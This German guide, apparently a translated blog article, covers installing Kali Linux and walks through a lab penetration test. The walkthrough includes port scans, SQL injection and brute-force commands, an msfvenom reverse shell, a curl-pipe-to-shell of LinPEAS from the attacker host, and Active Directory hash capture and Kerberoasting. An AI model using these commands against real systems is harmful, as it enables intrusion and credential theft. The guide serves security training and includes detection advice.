---
title: "Kali Linux: Was ist das? Download, Installation, Tools"
description: "Kali Linux im Überblick: welche Version du herunterlädst, wie du sie auf PC, VirtualBox oder USB installierst und welche Befehle für Penetrationstests taugen."
image: /kali-linux-distribuzione-pentest-ethical-hacking.webp
draft: false
date: 2027-01-01
categories:
  - guides-resources
subcategories:
  - concetti
tags:
  - Kali Linux
  - Penetration Testing
  - Ethical Hacking
  - Offensive Security
  - Security Tools
slug: kali-linux
keyword: kali linux
ai_label: translated
---
Kali Linux ist eine kostenlose Linux-Distribution auf Debian-Basis, entwickelt von Offensive Security für Penetrationstests, forensische Analysen und das Studium der Sicherheit. Der einfachste Einstieg ist die fertige virtuelle Maschine: Du lädst sie herunter, öffnest sie in VirtualBox oder VMware und meldest dich mit `kali` / `kali` an. Für den Desktop reichen 2 GB RAM, besser sind 8, wenn du Burp Suite nutzt. Die Befehle hier gelten für Kali 2026.4, die neueste Version am 31. Dezember 2026.

## Was ist Kali Linux und wofür braucht man es?

Kali Linux taugt für Penetrationstests, Schwachstellenanalysen, Forensik und Reverse Engineering. Das System bündelt Hunderte bereits eingerichteter Sicherheitstools. Es entstand 2013 nach BackTrack, und dieselbe Organisation, die hinter den Zertifizierungen OSCP, OSEP und OSWE steht, pflegt es. Du setzt es ein für:

- Penetrationstests von Netzen, Webanwendungen und Systemen, immer mit Erlaubnis des Eigentümers;
- Schwachstellenanalysen, also das Finden und Einstufen von Schwächen;
- **Forensik und Reverse Engineering** von Festplatten, Speicher und Programmen;
- **CTFs und Training** auf Plattformen wie HackTheBox und TryHackMe.

Für den Alltag ist Kali nicht gedacht, und die Entwickler raten davon ab, wenn du Linux noch nicht kennst. Du kannst trotzdem anfangen, wenn du es in einer virtuellen Maschine nutzt und vorher die wichtigsten Linux-Befehle lernst.

Drei Dinge vorweg:

- **Die Installation und Nutzung ist legal.** Fremde Systeme ohne Erlaubnis anzugreifen ist in den meisten Ländern eine Straftat; in Deutschland gilt dafür § 202a StGB.
- **Kali macht dich nicht anonym**: Es verbirgt deine IP-Adresse nicht.
- **Es macht dich nicht zum Hacker**: Die Wahl des Werkzeugs und das Verstehen des Ergebnisses bleiben deine Aufgabe.

> Nutze diese Werkzeuge nur auf eigenen Systemen, im Labor oder mit einer schriftlichen Erlaubnis.

## Kali Linux Download: Welche Version brauchst du?

Lade Kali nur von der [offiziellen Webseite](https://www.kali.org/get-kali/) herunter. Für den Einstieg nimm **Virtual Machines**; willst du Kali auf eine Festplatte installieren, nimm die ISO **Installer**.

| Wo du es nutzen willst | Was du herunterlädst | Was du vorher wissen solltest |
| --- | --- | --- |
| VirtualBox, VMware, Hyper-V | Virtual Machines | Die richtige Wahl zum Einstieg |
| Festplatte des PCs | ISO Installer, 64 Bit | Du brauchst 20 GB; die geführte Installation löscht die Festplatte |
| USB-Stick | ISO Live Boot | Nach dem Neustart sind die Änderungen weg, wenn du keine Persistenz einrichtest |
| Windows ohne VirtualBox | Kali für WSL | Keine WLAN-Angriffe |
| Mac mit Apple-Chip | ISO Installer ARM64 | Läuft in einer virtuellen Maschine, zum Beispiel mit UTM |
| Raspberry Pi | ARM-Image für dein Modell | Muss auf eine microSD mit mindestens 16 GB geschrieben werden |
| Android-Telefon | Kali NetHunter | Die Funktionen hängen vom Root-Zugriff ab |

Prüfe vor dem Einsatz, ob die Kali Linux ISO unbeschädigt ist. Unter Linux und macOS:

```bash
shasum -a 256 kali-linux-2026.4-installer-amd64.iso
```

Unter Windows:

```cmd
certutil -hashfile kali-linux-2026.4-installer-amd64.iso sha256
```

Das Ergebnis muss mit dem Hash übereinstimmen, der auf der Webseite steht. Ändert sich auch nur ein Zeichen, lade die Datei noch einmal herunter. Ob auch die Liste der Prüfsummen wirklich von Kali stammt, prüfst du über die Signatur: Mit dem bereits importierten offiziellen Schlüssel muss `gpg --verify SHA256SUMS.gpg SHA256SUMS` „Good signature“ melden.

## Kali Linux installieren

### VirtualBox und VMware: die fertige virtuelle Maschine

1. Entpacke das heruntergeladene Archiv mit 7-Zip.
2. Klicke in VirtualBox auf **Hinzufügen** und wähle die Datei `.vbox`. In VMware klickst du auf **Open a Virtual Machine** und wählst die Datei `.vmx`.
3. Weise mindestens 2 GB RAM zu.
4. Starte und melde dich mit dem Benutzer `kali` und dem Passwort `kali` an.
5. Lege einen Snapshot an: Wenn du etwas kaputt machst, kannst du in einer Minute dorthin zurückkehren.

Startet die Maschine nicht, aktiviere die Virtualisierung (Intel VT-x oder AMD-V) im BIOS; macht der Bildschirm Probleme, schalte die 3D-Beschleunigung aus.

Für WLAN-Tests in der virtuellen Maschine brauchst du einen USB-Adapter, der Monitor-Modus und Paketinjektion unterstützt.

### Kali Linux live: die portable Version auf USB

Du brauchst einen USB-Stick mit mindestens 8 GB, der dabei gelöscht wird. Öffne Etcher, wähle die Live-ISO mit **Flash from file**, wähle mit **Select target** den Stick aus und klicke auf **Flash!**. Dann startest du neu und wählst den Stick im Boot-Menü. Nimmt der Rechner den Stick nicht an, schalte Secure Boot in den Firmware-Einstellungen aus.

Um Dateien und Einstellungen zu behalten, brauchst du eine separate Persistenz-Partition; beim Start wählst du dann **Live USB Persistence**.

### Kali Linux unter Windows mit WSL

Öffne PowerShell als Administrator:

```powershell
wsl --install --distribution kali-linux
```

Starte den Rechner neu: Beim ersten Start fordert Kali dich auf, Benutzer und Passwort anzulegen. Das System ist minimal, deshalb installierst du die Tools danach mit den Metapaketen. Du fängst im Terminal an; willst du auch den Desktop, gibt es auf WSL 2 Win-KeX:

```bash
sudo apt update
sudo apt install -y kali-win-kex
kex --win -s
```

### Kali Linux in Docker

Wenn du Docker schon hast, öffnet dir ein Befehl in wenigen Sekunden ein Kali-Terminal:

```bash
docker run --tty --interactive kalilinux/kali-rolling
```

Das Image ist fast leer: Installiere im Container die Tools, die du brauchst, zum Beispiel `apt update && apt -y install kali-linux-headless`. Für einen schnellen Test im Terminal reicht das. Für den Desktop, WLAN oder ein komplettes Labor ist die virtuelle Maschine besser.

### Installation auf Festplatte und Dual Boot mit Windows

Sichere deine Dateien vorher woanders: Ein Fehler bei den Partitionen kann alles löschen. Willst du auch Windows behalten, deaktiviere den Schnellstart, gib mindestens 20 GB frei und wähle im Installer die geführte Option, die den größten zusammenhängenden freien Speicherplatz nutzt. Secure Boot musst du ausschalten, weil der Kernel von Kali nicht signiert ist. Wenn nach GRUB gefragt wird, gib die Festplatte an: Ohne diesen Schritt startet Kali nicht.

### Kali Linux auf Deutsch

Es gibt keine deutsche ISO: Wähle im Installer die Sprache auf dem ersten Bildschirm. In der fertigen virtuellen Maschine ist die Tastatur amerikanisch; so änderst du das:

```bash
sudo dpkg-reconfigure keyboard-configuration
sudo dpkg-reconfigure locales
```

Wähle im zweiten Menü `de_DE.UTF-8` aus und starte dann neu.

### Kali Linux auf dem Mac

Mit einem Apple-Chip erstellst du eine virtuelle Maschine in UTM, wählst **Virtualize** und nimmst die ISO Installer ARM64. Mit einem Intel-Prozessor brauchst du dagegen das 64-Bit-Image für PCs.

### Kali Linux auf Android: NetHunter

| Edition | Was du brauchst | Was du bekommst |
| --- | --- | --- |
| Rootless | Kein Root | Terminal, Kali-Pakete und Desktop |
| Lite | Telefon mit Root | Zusätzlich die NetHunter-App und Metasploit mit Datenbank |
| Vollständig | Root und Kernel für dein Modell | Zusätzlich WLAN-Injektion und HID-Angriffe, bei denen sich das Telefon als Tastatur ausgibt |

Fang mit Rootless an: Es funktioniert ohne Root, und die Garantie bleibt erhalten. Die Schritte stehen in der [NetHunter-Dokumentation](https://www.kali.org/docs/nethunter/). Root dagegen schwächt die Schutzmechanismen und kann die Garantie erlöschen lassen.

## Kali Linux nutzen: die ersten Schritte

### Kali Linux Standardpasswort ändern und System aktualisieren

Das Standardpasswort `kali` ist öffentlich bekannt: Ändere es sofort und aktualisiere dann das System.

```bash
passwd
sudo apt update && sudo apt -y full-upgrade
```

Wiederhole das Update regelmäßig, aber nicht während eines laufenden Tests. Welche Version du hast, zeigt:

```bash
grep VERSION /etc/os-release
```

Die 2026.4 ist am 24. Dezember 2026 erschienen, mit Kernel 7.2 und fünf neuen Tools. Hast du Kali schon, brauchst du keine neue ISO: Der Update-Befehl genügt.

### Fehlende Tools nachinstallieren

Ein Metapaket installiert eine ganze Gruppe von Tools. Unter WSL fängst du mit dem Standard an:

```bash
sudo apt install -y kali-linux-default
```

Für eine einzelne Kategorie nutzt du `kali-tools-web`, `kali-tools-passwords`, `kali-tools-wireless` oder `kali-tools-forensics`. Vermeide `kali-linux-everything`: Es belegt viel Platz und verlangsamt jedes Update.

## Kali Linux Tools: welches Tool in welcher Phase

Geh von der Frage aus, nicht vom Tool. Die Reihenfolge folgt den Phasen eines Angriffs nach der Cyber Kill Chain.

- **Was ist exponiert?** [Nmap](/de/artikel/nmap/) findet Hosts und Ports; [Shodan](/de/artikel/shodan/) zeigt, was im Internet bereits sichtbar ist.
- **Gibt es bekannte Schwachstellen?** OpenVAS und [Nessus](/de/artikel/nessus/) suchen sie mit automatischen Scans; die Ergebnisse musst du danach prüfen. Nessus ist nicht in den Repositories von Kali: Du lädst es von der Webseite von Tenable herunter.
- **Hält die Webanwendung stand?** [Burp Suite](/de/artikel/burp-suite/) dient dazu, Anfragen zu untersuchen und zu verändern, SQLmap prüft auf SQL Injections.
- **Halten die Passwörter?** [Hashcat](/de/artikel/hashcat/) und John the Ripper arbeiten auf den Hashes, Hydra testet Zugänge zu Netzwerkdiensten.
- **Ist die Schwachstelle ausnutzbar?** Metasploit Framework sammelt Exploits und Payloads.
- **Was läuft durchs Netz?** [Wireshark](/de/artikel/wireshark/) analysiert den Datenverkehr; Bettercap und Ettercap simulieren im Labor einen Man-in-the-Middle-Angriff.
- **Wie weit kommst du nach dem Zugriff?** Impacket arbeitet mit den Protokollen von Windows; NetExec, der Nachfolger von CrackMapExec, testet Zugangsdaten und Rechte auf vielen Hosts gleichzeitig; Ligolo-ng und ProxyChains erreichen interne Netze.
- **Was ist auf einer Maschine passiert?** Autopsy untersucht Festplatten, Volatility 3 den Speicher.
- **Was macht ein Binärprogramm?** Ghidra und GDB dienen dem Reverse Engineering.

## Kali Linux Befehle: ein Penetrationstest Schritt für Schritt

Hier findest du die komplette Kette, vom ersten Kontakt bis ins interne Netz. `192.0.2.10` ist das Ziel und `192.0.2.50` dein Kali: Trage deine eigenen Adressen ein. Die richtigen Laborrechner sind die absichtlich verwundbaren, in einem **Host-only**-Netz von VirtualBox, das von außen niemand erreicht.

![Vom Scan bis zur Domäne](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDQ4OSIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtLYWxpIHwgWmllbHJlY2huZXIgfCBEb23DpG5lbmNvbnRyb2xsZXImcXVvdDssICZxdW90OzEgJmd0OyAyIHwgU2NhbiB2b24gUG9ydHMgdW5kIERpZW5zdGVuJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IEV4cGxvaXQgb2RlciBnZWZ1bmRlbmVzIFBhc3N3b3J0JnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IFJldmVyc2UgU2hlbGwmcXVvdDssICZxdW90OzEgJmd0OyAzIHwgQW5mcmFnZSBkZXIgVGlja2V0cyZxdW90OywgJnF1b3Q7MyAmZ3Q7IDEgfCBIYXNoZXMgenVtIFRlc3RlbiBtaXQgSGFzaGNhdCZxdW90O11dIj4KICA8ZGVmcz4KICAgIDxtYXJrZXIgaWQ9ImFycm93IiB2aWV3Qm94PSIwIDAgMTAgMTAiIHJlZlg9IjkiIHJlZlk9IjUiIG1hcmtlcldpZHRoPSI4IiBtYXJrZXJIZWlnaHQ9IjgiIG9yaWVudD0iYXV0by1zdGFydC1yZXZlcnNlIj4KICAgICAgPHBhdGggZD0iTTAsMCBMMTAsNSBMMCwxMCB6IiBmaWxsPSIjZmZmZmZmIi8+CiAgICA8L21hcmtlcj4KICAgIDxtYXJrZXIgaWQ9ImFycm93UmVkIiB2aWV3Qm94PSIwIDAgMTAgMTAiIHJlZlg9IjkiIHJlZlk9IjUiIG1hcmtlcldpZHRoPSI4IiBtYXJrZXJIZWlnaHQ9IjgiIG9yaWVudD0iYXV0by1zdGFydC1yZXZlcnNlIj4KICAgICAgPHBhdGggZD0iTTAsMCBMMTAsNSBMMCwxMCB6IiBmaWxsPSIjZmYwMTAzIi8+CiAgICA8L21hcmtlcj4KICA8L2RlZnM+CiAgPHJlY3Qgd2lkdGg9IjU2MCIgaGVpZ2h0PSI0ODkiIGZpbGw9IiM2YjAwMDEiLz4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9Ijc1IiB4Mj0iMTAxLjMzMyIgeTI9IjQ3NyIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSIyODAiIHkxPSI3NSIgeDI9IjI4MCIgeTI9IjQ3NyIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0NTguNjY3IiB5MT0iNzUiIHgyPSI0NTguNjY3IiB5Mj0iNDc3IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPHJlY3QgeD0iMzQuNzk0NSIgeT0iODkiIHdpZHRoPSIzMTEuNzQ0IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjExMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+MS4gU2NhbiB2b24gUG9ydHMgdW5kIERpZW5zdGVuPC90ZXh0PgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMTM4IiB4Mj0iMjc2IiB5Mj0iMTM4IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSI1Ni45NDM1IiB5PSIxNjIiIHdpZHRoPSIyNjcuNDQ2IiBoZWlnaHQ9IjU4IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjE4NCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4gRXhwbG9pdCBvZGVyIGdlZnVuZGVuZXM8L3RleHQ+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iMjA3IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj5QYXNzd29ydDwvdGV4dD4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9IjIzNCIgeDI9IjI3NiIgeTI9IjIzNCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTAxLjgxOSIgeT0iMjU4IiB3aWR0aD0iMTc3LjY5NSIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIyODAiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjMuIFJldmVyc2UgU2hlbGw8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjMwNyIgeDI9IjEwNS4zMzMiIHkyPSIzMDciIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjE2My44MDMiIHk9IjMzMSIgd2lkdGg9IjIzMi4zOTMiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIzNTMiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjQuIEFuZnJhZ2UgZGVyIFRpY2tldHM8L3RleHQ+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSIzODAiIHgyPSI0NTQuNjY3IiB5Mj0iMzgwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxMTAuMDY4IiB5PSI0MDQiIHdpZHRoPSIzMzkuODY0IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iNDI2IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj41LiBIYXNoZXMgenVtIFRlc3RlbiBtaXQgSGFzaGNhdDwvdGV4dD4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9IjQ1MyIgeDI9IjEwNS4zMzMiIHkyPSI0NTMiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjEwMS4zMzMiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPkthbGk8L3RleHQ+CiAgPHJlY3QgeD0iMTk4LjY2NyIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPlppZWxyZWNobmVyPC90ZXh0PgogIDxyZWN0IHg9IjM3Ny4zMzMiIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iNDU4LjY2NyIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+RG9tw6RuZW5jb250cm9sbGVyPC90ZXh0Pgo8L3N2Zz4K)

### Scan: Rechner, Ports und Dienste finden

```bash
# Eingeschaltete Rechner im Netz
sudo nmap -sn 192.0.2.0/24
# Alle TCP-Ports, dann die Details nur der offenen
sudo nmap -p- -oA ports 192.0.2.10
sudo nmap -sC -sV -p 21,80,445 -oA services 192.0.2.10
# Öffentliche Exploits für die gefundene Version
searchsploit "vsftpd 2.3.4"
```

`-sV` erkennt Programm und Version, `-sC` startet die Standard-Skripte, `-oA` speichert alles in einer Datei. Ein Treffer von searchsploit ist eine Hypothese: Die Distribution kann die Lücke schon geschlossen haben, ohne dass sich die Versionsnummer ändert. Die weiteren Optionen stehen im Leitfaden zu [Nmap](/de/artikel/nmap/).

### Angriff auf eine Webseite

Suche zuerst nach versteckten Seiten und prüfe dann die Parameter. Die Wortlisten liegen in `/usr/share/seclists`, nach `sudo apt install seclists`.

```bash
# Versteckte Seiten und Ordner
ffuf -u http://192.0.2.10/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -e .php,.bak -fc 404
# Gefährliche Dateien und schwache Konfigurationen
nikto -host http://192.0.2.10
# SQL Injection: Liste der Datenbanken, aus einer mit Burp Suite gespeicherten Anfrage
sqlmap -r request.txt --batch --dbs
```

Eine `.bak`-Datei ist oft die Kopie einer PHP-Datei mit dem Datenbankpasswort darin. Manuelle Tests machst du mit [Burp Suite](/de/artikel/burp-suite/); alles Weitere steht im Leitfaden zu SQLmap.

### Angriff auf Passwörter

```bash
# Die Liste rockyou nur einmal entpacken
sudo gunzip /usr/share/wordlists/rockyou.txt.gz
# Anmeldeversuche per SSH, vier gleichzeitig, Stopp beim ersten richtigen Passwort
hydra -l admin -P /usr/share/wordlists/rockyou.txt -t 4 -f ssh://192.0.2.10
# Hashes schon erbeutet: Die Suche läuft auf deinem Rechner
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
```

Hydra macht viel Lärm und kann Konten sperren: Prüfe vorher das Limit für Fehlversuche. John und [Hashcat](/de/artikel/hashcat/) dagegen arbeiten auf deinem eigenen Rechner, das Ziel merkt nichts.

### Exploit und Reverse Shell

Eine **Reverse Shell** ist ein Terminal des Ziels, das sich mit dir verbindet. Du bereitest die Datei vor, lauschst und lässt sie auf dem Laborrechner ausführen.

```bash
# Datei für Linux, die sich auf Port 4444 mit deinem Kali verbindet
msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.0.2.50 LPORT=4444 -f elf -o shell.elf
# Auf deinem Kali lauschen
nc -lvnp 4444
# Aktueller Ordner über Web verfügbar, um die Datei vom Ziel zu laden
python3 -m http.server 8000
```

Hat die gefundene Version ein fertiges Modul, erledigt Metasploit alles allein: `msfconsole -q`, dann `search`, `use`, `set RHOSTS` und `run`.

### Privilege Escalation: vom Benutzer zu root

Nach dem Einstieg bist du fast immer ein normaler Benutzer. Diese Befehle, auf dem Ziel ausgeführt, suchen den Weg zu root:

```bash
# Wer du bist und was du als root starten kannst
id
sudo -l
# Programme, die mit den Rechten des Besitzers laufen
find / -perm -4000 -type f 2>/dev/null
# Automatische Prüfung: LinPEAS, von deinem Kali geladen
curl http://192.0.2.50:8000/linpeas.sh | sh
```

LinPEAS kommt mit `sudo apt install peass` und liegt in `/usr/share/peass/linpeas`: Starte den Webserver aus diesem Ordner. Rot und gelb markiert es die wahrscheinlichsten Wege.

### Windows und Active Directory

```bash
# NetNTLMv2-Hashes im Netz abfangen
sudo responder -I eth0 -v
# Freigaben, die ein gefundener Benutzer lesen kann
nxc smb 192.0.2.0/24 -u user -p 'Password1' --shares
# Kerberoasting: Service-Tickets, danach mit Hashcat testen
impacket-GetUserSPNs lab.local/user:'Password1' -dc-ip 192.0.2.20 -request
# Karte der Wege zu Domain Admin
bloodhound-python -d lab.local -u user -p 'Password1' -ns 192.0.2.20 -c All --zip
# Fernterminal, wenn der Benutzer WinRM nutzen darf
evil-winrm -i 192.0.2.10 -u user -p 'Password1'
```

Die Reihenfolge entspricht einem echten Angriff: erst ein beliebiger Benutzer, dann Dienste mit schwachen Passwörtern, zuletzt der Weg zum Domänenadministrator. Zu jedem Schritt gibt es einen eigenen Leitfaden: Responder, Impacket und NetExec, der Nachfolger von CrackMapExec.

Ist vom übernommenen Rechner aus ein anderes Netz erreichbar, bringen dich Ligolo-ng oder ProxyChains hinein. Notiere am Ende Befehl, Uhrzeit und Ergebnis: Ohne das lässt sich der Bericht nicht schreiben.

## Kali-Angriffe erkennen und sich schützen

Kali blockierst du nicht: Du erkennst, was seine Tools tun, und diese laufen auch anderswo.

| Angriff | Was du in den Logs siehst | Erste Abwehr |
| --- | --- | --- |
| Scan | Eine einzige Quelle berührt viele Ports oder viele Hosts | Exponierte Dienste reduzieren und die übrigen aktualisieren |
| Brute Force | Viele fehlgeschlagene Anmeldungen, dann eine erfolgreiche | Mehrfaktor-Authentifizierung und Limit für Versuche |
| Webangriff | Schübe abnormaler Parameter und Fehler | Anwendung korrigieren und Anfragen filtern |
| Man-in-the-Middle | Die MAC-Adresse des Gateways ändert sich | Dynamic ARP Inspection auf den Switches |
| Abgreifen von NTLM-Hashes | Unerwartete LLMNR- und NBT-NS-Antworten | Beide Protokolle deaktivieren, da Responder sie ausnutzt |

Sammle die Logs an einer zentralen Stelle und prüfe die Warnungen mit einem autorisierten Scan: Schlägt nichts an, muss die Regel korrigiert werden. Für Übungen auf der Verteidigungsseite gibt es **Kali Purple**, eine eigene ISO mit Tools wie Suricata, Zeek und Elastic Security.

Schütze auch dein Kali, denn dort liegen Zugangsdaten und Berichte. Dieser Befehl zeigt die offenen Ports und das Programm, das sie öffnet:

```bash
sudo ss -tulpn
```

## Häufige Fragen zu Kali Linux

### Kann ich Kali Linux als Hauptsystem nutzen?

Du kannst, aber es lohnt sich nicht: Kali ist für Tests gedacht, nicht für den Alltag. Behalte dein System und öffne Kali in einer virtuellen Maschine.

### Kali Linux vs Parrot OS oder Ubuntu: Was ist besser?

Kali, wenn du dich auf Offensive-Security-Zertifikate vorbereitest oder Penetrationstests machst. Parrot OS hat ähnliche Tools und eignet sich eher für den allgemeinen Gebrauch. Ubuntu taugt, um Linux zu lernen.

### Wie viel RAM braucht Kali Linux?

Für die Live-Version vom USB-Stick reichen 4 GB. Für eine virtuelle Maschine ist das wenig, denn sie teilt den Speicher mit dem System, das sie hostet.

### Nutzen Hacker Kali Linux wirklich?

Kali Linux wird oft bei Penetrationstests und in Schulungen eingesetzt, ist aber nicht Pflicht: Dieselben Tools laufen auch auf anderen Distributionen.

### Muss ich programmieren können?

Zum Einstieg nicht: Zuerst brauchst du Terminal und Netzwerke. Bash und Python werden nützlich, um eine Kontrolle zu automatisieren oder einen Exploit zu verstehen.

## Quellen

- [Kali Linux: offizielle Images, Installation und Anforderungen](https://www.kali.org/get-kali/)
- [Kali Linux: Versionshinweise, Zielgruppe, Benutzer und Metapakete](https://www.kali.org/docs/introduction/should-i-use-kali-linux/)
- [Kali NetHunter: Editionen für Android](https://www.kali.org/docs/nethunter/)
